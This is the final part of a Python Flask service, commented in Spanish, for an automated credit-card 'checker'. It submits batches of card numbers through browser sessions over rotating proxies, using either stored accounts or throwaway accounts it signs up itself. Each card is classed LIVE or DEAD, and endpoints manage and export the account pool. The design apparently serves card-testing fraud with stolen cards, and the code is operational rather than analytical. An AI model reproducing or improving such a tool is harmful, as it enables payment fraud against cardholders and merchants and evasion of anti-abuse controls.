        'timestamp': datetime.now().isoformat(),
    })


@app.route('/api/proxy-test', methods=['GET'])
def proxy_test_endpoint():
    if not PROXY_ENABLED:
        return jsonify({'enabled': False, 'message': 'Proxy deshabilitado'})
    import requests as _requests
    proxy = _build_proxy_config()
    if not proxy:
        return jsonify({'enabled': False, 'error': 'config incompleta'}), 500
    proxy_url = f"http://{proxy['username']}:{proxy['password']}@{PROXY_HOST}:{PROXY_PORT}"
    proxies = {'http': proxy_url, 'https': proxy_url}
    try:
        r = _requests.get('http://httpbin.org/ip', proxies=proxies, timeout=20)
        return jsonify({
            'enabled': True, 'server': proxy['server'],
            'username_masked': proxy['username'][:60] + '...',
            'ip_response': r.json(),
        })
    except Exception as e:
        return jsonify({'enabled': True, 'error': str(e)}), 500


# ── CHECKER MODE ENDPOINTS ───────────────────────────────
@app.route('/api/session-status', methods=['GET'])
def session_status_endpoint():
    if MODE != 'checker':
        return jsonify({'error': f'MODE={MODE}', 'mode': MODE}), 400
    try:
        return jsonify(_submit_to_worker(_w_session_status, timeout=30))
    except Exception:
        return jsonify({'active': False, 'account': None, 'created_at': None, 'last_used_at': None})


@app.route('/api/end-session', methods=['POST'])
def end_session_endpoint():
    try:
        _submit_to_worker(_w_end_session, timeout=60)
    except Exception as e:
        logger.warning(f"end-session: {e}")
    return jsonify({'success': True, 'session_active': False, 'stats': account_store.stats()})


@app.route('/api/cancel-current', methods=['POST'])
def cancel_current_endpoint():
    logger.warning("🚫 cancel-current")
    try:
        _submit_to_worker(_w_end_session, timeout=45)
    except Exception as e:
        _kill_orphan_chromium(reason="cancel_current")
    return jsonify({'success': True, 'message': 'Cancelado'})


@app.route('/api/warm-session', methods=['POST'])
def warm_session_endpoint():
    if MODE != 'checker':
        return jsonify({'error': f'MODE={MODE}', 'mode': MODE}), 400
    if not _check_lock.acquire(blocking=False):
        return jsonify({'success': False, 'status': 'BUSY'}), 429
    try:
        result = _submit_to_worker(_w_warm_session, timeout=600)
        if not result.get('success') and result.get('status') == 'NO_ACCOUNTS':
            return jsonify(result), 503
        return jsonify(result)
    except Exception as e:
        return jsonify({'success': False, 'status': 'ERROR', 'reason': str(e)[:120]}), 500
    finally:
        _check_lock.release()


@app.route('/api/check-card', methods=['POST'])
def check_card():
    """
    - MODE=checker: usa cuenta ready del store, procesa tarjetas
    - MODE=creator: crea cuenta efímera, procesa tarjetas, descarta cuenta
    """
    data = request.json or {}
    card = (data.get('card') or '').strip()
    cards_body = data.get('cards')
    force_end = bool(data.get('end_session', False))

    if isinstance(cards_body, list) and cards_body:
        cards_to_process = [str(c).strip() for c in cards_body if c]
    elif card and '|' in card:
        cards_to_process = [card]
    elif cards_body == [] or (not card and not cards_body):
        cards_to_process = []
    else:
        cards_to_process = list(CARD_INPUTS)

    # force_end solo aplica en checker
    if force_end and MODE == 'checker':
        try:
            _submit_to_worker(_w_end_session, timeout=60)
        except Exception:
            pass
        return jsonify({'success': True, 'status': 'SESSION_CLOSED',
                        'session_active': False, 'card_results': []})

    if not cards_to_process:
        return jsonify({'success': False, 'status': 'NO_CARDS',
                        'message': 'Sin tarjetas a procesar'}), 400

    if not _check_lock.acquire(blocking=False):
        resp = jsonify({'success': False, 'status': 'BUSY', 'message': 'Verificación en progreso'})
        resp.headers['Retry-After'] = '60'
        return resp, 429

    try:
        # ═══ MODE=CREATOR: create-and-check efímero ═══
        if MODE == 'creator':
            max_accounts = int(data.get('max_accounts', DEFAULT_MAX_ACCOUNTS))
            max_accounts = max(1, min(max_accounts, 10))  # clamp 1..10
            logger.info(
                f"🏭 [creator] create-and-check: "
                f"{len(cards_to_process)} tarjeta(s) × max {max_accounts} cuenta(s)"
            )

            try:
                wr = _submit_to_worker(
                    _w_create_and_check_with_retry,
                    cards_to_process, max_accounts,
                    timeout=900  # 15 min timeout (crear + check + retries)
                )
            except TimeoutError as e:
                logger.error(f"❌ Worker timeout (creator): {e}")
                _kill_orphan_chromium(reason="creator_timeout")
                return jsonify({
                    'success': False, 'status': 'WORKER_TIMEOUT',
                    'reason': 'worker_timeout',
                    'message': 'El flujo tardó demasiado (>15min)',
                }), 504
            except Exception as e:
                logger.error(f"❌ [creator] worker error: {e}")
                return jsonify({
                    'success': False, 'status': 'ERROR',
                    'reason': f'exception: {str(e)[:100]}',
                }), 500

            card_results = wr.get('card_results', [])

            if not card_results:
                return jsonify({
                    'success': False,
                    'status': 'ERROR',
                    'reason': wr.get('error', 'no_results'),
                    'message': 'No se pudo crear cuenta ni procesar tarjetas',
                    'attempts': wr.get('attempts', 0),
                    'response': {
                        'screenshot': wr.get('screenshot'),
                        'screenshot_reason': wr.get('screenshot_reason'),
                        'screenshot_card': wr.get('screenshot_card'),
                    },
                }), 500

            # Determinar status global
            determined = [r for r in card_results if r['status'] in ('LIVE', 'DEAD')]
            if determined:
                resp_status = determined[0]['status']
                resp_reason = determined[0]['reason']
            else:
                resp_status = card_results[0]['status']
                resp_reason = card_results[0]['reason']

            return jsonify({
                'success': resp_status in ('LIVE', 'DEAD'),
                'status': resp_status,
                'reason': resp_reason,
                'mode': 'creator',
                'message': f'Cuenta efímera {wr.get("email")}: '
                           f'{len(card_results)}/{len(cards_to_process)} tarjeta(s) procesada(s)',
                'email': wr.get('email'),
                'email_ephemeral': True,  # NUNCA se guardó
                'attempts': wr.get('attempts', 1),
                'card_results': card_results,
                'session_active': False,  # efímera
                'processed_count': len(card_results),
                'total_count': len(cards_to_process),
                'response': {
                    'screenshot': wr.get('screenshot'),
                    'screenshot_reason': wr.get('screenshot_reason'),
                    'screenshot_card': wr.get('screenshot_card'),
                },
            })

        # ═══ MODE=CHECKER: flow normal con cuenta ready ═══
        try:
            wr = _submit_to_worker(_w_process_payment, cards_to_process, timeout=300)
        except TimeoutError as e:
            logger.error(f"❌ Worker timeout (checker): {e}")
            _kill_orphan_chromium(reason="check_card_timeout")
            try:
                _worker_state.update({k: None for k in _worker_state})
            except Exception:
                pass
            return jsonify({'success': False, 'status': 'WORKER_TIMEOUT',
                            'reason': 'worker_timeout'}), 504
        except Exception as e:
            logger.error(f"❌ [checker] worker error: {e}")
            return jsonify({'success': False, 'status': 'ERROR',
                            'reason': f'exception: {str(e)[:100]}'}), 500

        if wr.get('no_accounts'):
            resp = jsonify({'success': False, 'status': 'NO_ACCOUNTS',
                            'message': 'No hay cuentas ready.', 'stats': wr.get('stats', {})})
            resp.headers['Retry-After'] = '60'
            return resp, 503

        if not wr.get('ok'):
            return jsonify({
                'success': False, 'status': 'ERROR', 'reason': wr.get('reason', 'unknown'),
                'response': {
                    'screenshot': wr.get('screenshot'),
                    'screenshot_reason': wr.get('screenshot_reason'),
                    'screenshot_card': wr.get('screenshot_card'),
                },
            }), 500

        card_results = wr['card_results']
        close_reason = wr['close_reason']
        account_email = wr['email']

        if len(card_results) == 1:
            resp_status = card_results[0]['status']
            resp_reason = card_results[0]['reason']
        elif card_results:
            determined = [r for r in card_results if r['status'] in ('LIVE', 'DEAD')]
            if determined:
                resp_status = determined[0]['status']
                resp_reason = determined[0]['reason']
            else:
                resp_status = card_results[0]['status']
                resp_reason = card_results[0]['reason']
        else:
            resp_status = 'ERROR'
            resp_reason = close_reason or 'no_results'

        return jsonify({
            'success': resp_status in ('LIVE', 'DEAD'),
            'status': resp_status, 'reason': resp_reason,
            'mode': 'checker',
            'message': f'{len(card_results)}/{len(cards_to_process)} procesada(s) en {account_email}',
            'email': account_email, 'card_results': card_results,
            'session_active': _worker_state['page'] is not None,
            'session_closed': close_reason is not None,
            'session_close_reason': close_reason,
            'processed_count': len(card_results), 'total_count': len(cards_to_process),
            'response': {
                'screenshot': wr.get('screenshot'),
                'screenshot_reason': wr.get('screenshot_reason'),
                'screenshot_card': wr.get('screenshot_card'),
            },
        })

    except Exception as e:
        logger.error(f"❌ [check-card] {e}")
        return jsonify({'success': False, 'status': 'ERROR',
                        'reason': f'exception: {str(e)[:100]}'}), 500
    finally:
        _check_lock.release()


# ── ACCOUNT STORE (compartido, para checker) ─────────────
@app.route('/api/accounts', methods=['GET'])
def list_accounts_endpoint():
    status = request.args.get('status')
    accounts = account_store.list_accounts(status) if status else account_store.list_accounts()
    return jsonify({'stats': account_store.stats(), 'accounts': accounts})


@app.route('/api/accounts/import', methods=['POST'])
def import_accounts_endpoint():
    if not SYNC_TOKEN:
        return jsonify({'error': 'SYNC_TOKEN no configurado'}), 500
    if request.headers.get('X-Sync-Token', '') != SYNC_TOKEN:
        return jsonify({'error': 'Token inválido'}), 401
    data = request.json or {}
    accounts = data.get('accounts', [])
    if not isinstance(accounts, list):
        return jsonify({'error': 'accounts debe ser lista'}), 400
    return jsonify({'success': True, **account_store.import_accounts(accounts)})


@app.route('/api/accounts/export', methods=['GET'])
def export_accounts_endpoint():
    return jsonify(account_store.export_ready())


@app.route('/api/accounts/reset-in-use', methods=['POST'])
def reset_in_use_endpoint():
    return jsonify({'success': True, 'reset': account_store.reset_in_use()})


@app.route('/api/accounts/recover-stale', methods=['POST'])
def recover_stale_endpoint():
    data = request.json or {}
    n = account_store.recover_stale_in_use(minutes=int(data.get('minutes', 0)))
    return jsonify({'success': True, 'recovered': n, 'stats': account_store.stats()})


@app.route('/api/accounts/force-ready', methods=['POST'])
def force_ready_endpoint():
    data = request.json or {}
    email = data.get('email')
    if not email:
        return jsonify({'error': 'falta email'}), 400
    ok = account_store.force_ready(email)
    return jsonify({'success': ok, 'stats': account_store.stats()})


@app.route('/api/accounts/diagnose', methods=['GET'])
def diagnose_accounts_endpoint():
    try:
        all_accs = account_store.list_accounts()
        by_status = {}
        for a in all_accs:
            s = a.get('status', 'unknown')
            by_status[s] = by_status.get(s, 0) + 1
        return jsonify({'stats': account_store.stats(),
                        'total_accounts': len(all_accs), 'by_status': by_status})
    except Exception as e:
        return jsonify({'error': str(e)}), 500


@app.route('/api/accounts/nuke-ready', methods=['POST'])
def nuke_ready_endpoint():
    try:
        all_accs = account_store.list_accounts()
        forced = 0
        for acc in all_accs:
            email = acc.get('email')
            if email and acc.get('status') != 'ready':
                if account_store.force_ready(email):
                    forced += 1
        return jsonify({'success': True, 'forced': forced, 'stats': account_store.stats()})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)}), 500


# ── DEBUG SCREENSHOTS ────────────────────────────────────
def _check_debug_token():
    provided = request.headers.get('X-Debug-Token', '') or request.args.get('token', '')
    return bool(DEBUG_BROWSE_TOKEN) and provided == DEBUG_BROWSE_TOKEN


@app.route('/api/debug/screenshots', methods=['GET'])
def debug_screenshots_list():
    if not _check_debug_token():
        return jsonify({'error': 'token inválido'}), 401
    try:
        if not os.path.isdir(DEBUG_SCREENSHOTS_DIR):
            return jsonify({'files': [], 'dir': DEBUG_SCREENSHOTS_DIR, 'total': 0})
        files = []
        for fname in sorted(os.listdir(DEBUG_SCREENSHOTS_DIR), reverse=True):
            if not fname.lower().endswith('.png'):
                continue
            fpath = os.path.join(DEBUG_SCREENSHOTS_DIR, fname)
            try:
                st = os.stat(fpath)
                files.append({'name': fname, 'size': st.st_size,
                              'mtime': datetime.fromtimestamp(st.st_mtime).isoformat()})
            except Exception:
                continue
        return jsonify({'total': len(files), 'dir': DEBUG_SCREENSHOTS_DIR, 'files': files[:300]})
    except Exception as e:
        return jsonify({'error': str(e)}), 500


@app.route('/api/debug/screenshots/<path:fname>', methods=['GET'])
def debug_screenshots_serve(fname):
    if not _check_debug_token():
        return jsonify({'error': 'token inválido'}), 401
    safe = os.path.basename(fname)
    if not safe.lower().endswith('.png'):
        return jsonify({'error': 'solo .png'}), 400
    fpath = os.path.join(DEBUG_SCREENSHOTS_DIR, safe)
    if not os.path.isfile(fpath):
        return jsonify({'error': 'no existe'}), 404
    return send_file(fpath, mimetype='image/png')


# ================================================================
# BOOT
# ================================================================
if __name__ == '__main__':
    port = int(os.environ.get('PORT', 8080))
    logger.info("=" * 70)
    logger.info(f"🔍 v9.1 — MODE={MODE.upper()}")
    logger.info(f"   HEADLESS: {HEADLESS} | SLOW_MO: {SLOW_MO}ms")
    if MODE == 'checker':
        logger.info(f"   → CHECKER: login con cuenta existente del store → tarjetas")
        logger.info(f"   POST_LOGIN_SETTLE: {POST_LOGIN_SETTLE}s | OTP_WAIT: {OTP_WAIT}s")
    else:
        logger.info(f"   → CREATOR: crear cuenta efímera → check → DESCARTAR")
        logger.info(f"   ⚠️  Las cuentas NO se guardan en account_store")
        logger.info(f"   MAX_SIGNUP_RETRIES: {MAX_SIGNUP_RETRIES} | CAPTCHA_WAIT: {CAPTCHA_WAIT}s")
        logger.info(f"   DEFAULT_MAX_ACCOUNTS: {DEFAULT_MAX_ACCOUNTS}")
    logger.info(
        f"   PROXY: {'✅ ' + PROXY_HOST + ':' + PROXY_PORT if PROXY_ENABLED else '❌ OFF'}"
        f"{' (sticky ' + str(PROXY_SESSION_LIFE_MIN) + 'min)' if PROXY_ENABLED and PROXY_SESSION_LIFE_MIN > 0 else ''}"
    )
    logger.info(f"   DEBUG_BROWSE_TOKEN: {'✅' if DEBUG_BROWSE_TOKEN else '❌'}")
    logger.info("=" * 70)

    try:
        recovered = account_store.recover_stale_in_use(minutes=0)
        if recovered:
            logger.warning(f"🔄 Liberadas {recovered} cuentas in_use")
    except Exception:
        pass

    _force_all_ready_on_boot()
    _ensure_worker()
    logger.info(f"📊 Stats: {account_store.stats()}")
    logger.info(f"🚀 v9.1 puerto {port} | MODE={MODE}")
    app.run(host='0.0.0.0', port=port, threaded=True)